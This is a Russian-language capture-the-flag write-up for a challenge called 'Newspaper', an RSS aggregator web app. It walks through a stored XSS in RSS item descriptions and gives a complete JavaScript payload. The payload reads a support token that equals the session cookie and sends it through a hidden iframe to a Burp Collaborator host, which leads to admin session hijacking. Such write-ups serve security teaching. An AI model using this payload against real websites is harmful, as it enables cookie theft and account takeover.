# Newspaper

## Описание
Агрегатор новостей, позволяющий добавлять RSS-ленты в общий список.

## Решение
1) Регистрируем пользователя на странице `/register`

![](./images/1.png)

2) Логинимся на `/login`

![](./images/2.png)

3) Видим в профиле input для добавления ссылки на RSS ленту и ссылку "Any problems?"

![](./images/3.png)

4) При добавлении RSS ленты можем заметить, что контент из `<description>` item'а берётся как есть.

То есть при добавлении ленты с содержимым
```
<?xml version="1.0"?>
<rss version="2.0">
  <channel>
    <title>ARGENDO</title>
    <link>https://t.me/iamargendo</link>
    <description>test</description>
    <item>
      <title>RSS IS COOL!</title>
      <link>https://t.me/iamargendo</link>
      <description>
	      Such a lovely description!
      </description>
      <pubDate>Sun, 14 Sep 2025 12:00:00 GMT</pubDate>
    </item>
  </channel>
</rss>
```
мы получим: 

![](./images/4.png)

а при добавлении ленты с содержимым вида
```
<?xml version="1.0"?>
<rss version="2.0">
  <channel>
    <title>ARGENDO</title>
    <link>https://t.me/iamargendo</link>
    <description>test</description>
    <item>
      <title>RSS IS COOL!</title>
      <link>https://t.me/iamargendo</link>
      <description><![CDATA[
      <script>alert('pwned!')</script>
      ]]></description>
      <pubDate>Sun, 14 Sep 2025 12:00:00 GMT</pubDate>
    </item>
  </channel>
</rss>
```

у нас стрельнёт `alert()`:

![](./images/5.png)

5) Тем не менее, если мы посмотрим в storage браузера, то увидим, что наша сессионная cookie HttpOnly, что не даст нам перехватить её через XSS

![](./images/6.png)

6) Вспоминаем о ссылке "Any problems?" на странице профиля, переходим по ней и видим наш User ID, Username и Request Token for Support

![](./images/7.png)


7) При декодировании Request Token for Support из Base64 видим, что это наша сессионная cookie, что даёт нам возможность её получения через XSS несмотря на HttpOnly флаг

![](./images/8.png)

8) Создаём на внешнем сервере RSS-ленту с содержимым:

```
<?xml version="1.0"?>
<rss version="2.0">
  <channel>
    <title>ARGENDO</title>
    <link>https://t.me/iamargendo</link>
    <description>test</description>
    <item>
      <title>ARGENDO WAS HERE!</title>
      <link>https://t.me/iamargendo</link>
      <description><![CDATA[
      <script>
      (function() {
          fetch('/support', { credentials: 'include' })
              .then(r => r.text())
              .then(d => {
                  const parser = new DOMParser();
                  const doc = parser.parseFromString(d, 'text/html');
                  const targetDiv = doc.querySelector('div[style*="width: 42%"][style*="word-wrap: break-word"][style*="overflow-wrap: break-word"]');

                  if (targetDiv) {
                      const base64Value = targetDiv.textContent.trim();
                      let exfilIframe = document.createElement('iframe');
                      exfilIframe.style.display = 'none';
                      exfilIframe.src = `https://BURP-COLLABORATOR/?token=${encodeURIComponent(base64Value)}`;
                      document.body.appendChild(exfilIframe);
                  }
              });
      })();
      </script>
      ]]></description>
      <pubDate>Sun, 14 Sep 2025 12:00:00 GMT</pubDate>
    </item>
  </channel>
</rss>
```

и добавляем её:

![](./images/9.png)

Она позволит нам через `{ credentials: 'include' }` сделать запрос с сессионной cookie к странице `/support` и отуда прислать на Burp Collaborator Request Token for Support.

9) Теперь ловим запрос на Collaborator'е, декодим переданное Base64 значение и получаем сессионную cookie админа: 

![](./images/10.png)

10) Подставляем её себе, обращаемся на `/admin`, который также есть в пользовательском интерфейсе если пользователь является администратором, получаем флаг:

![](./images/11.png)
